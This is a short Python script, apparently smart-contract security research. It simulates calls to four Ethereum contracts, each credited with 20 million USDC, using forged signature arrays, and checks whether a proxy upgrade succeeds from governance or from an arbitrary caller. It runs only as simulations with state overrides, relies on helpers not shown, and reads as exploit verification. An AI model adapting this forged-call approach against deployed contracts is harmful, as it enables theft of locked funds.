from fx import *
V={'0xc340779f373bc6fcb72f3c82fe275464a5beb742':20000000,'0x1827778e92058823d1c577075907406959e38bf5':20000000,'0xa27e0cc6928c91e0e09a4f358cc4281f4129f225':20000000,'0xc9dcd74cde4691e53b2dda862def10f73cf14744':20000000}
S3=int(k('0x'+w(3)),16)
ID='0x'+'33'*32; DL=1900000000
for a,amt in V.items():
    print(a[:10],[rpc('eth_getStorageAt',a,hex(S3+j),B)[-40:] for j in range(3)])
    ov={a:{'stateDiff':{hex(S3+j):'0x'+w(AD[j]) for j in (0,1)}},**bal(USDC,9,a,amt)}
    mk=lambda s: cdr('0x07a1d61d','bytes32,address,address,uint256,uint64,uint256,bytes[]',ID,USDC,ATT,amt,DL,3,f'[{s[0]},{s[1]}]')
    f=forged(a,mk,2,ov,tok=USDC); print('  forged',str(f[1])[:200]); 
    if f[0]: print('  as deployed',str(sim(RUN,f[0],{**bal(USDC,9,a,amt),RUN:{'code':RC}}))[:150])
    g='0x'+sim(a,cd('governance()'))[-40:]; print('  upgrade by gov',sim(a,cd('upgradeToAndCall(address,bytes)','0xb9b44c889cbaf094e8d7ab2002b9202fd1960e62','0x'),frm=g),'by other',str(sim(a,cd('upgradeToAndCall(address,bytes)','0xb9b44c889cbaf094e8d7ab2002b9202fd1960e62','0x')))[:110])
g='0x8191d4791696596fad0b59a666d94f0f7b2ddfa1'; print('gov',rpc('eth_getCode',g,B)[:60],[str(sim(g,cd(f+'()')))[:400] for f in('VERSION','getThreshold','getOwners')])
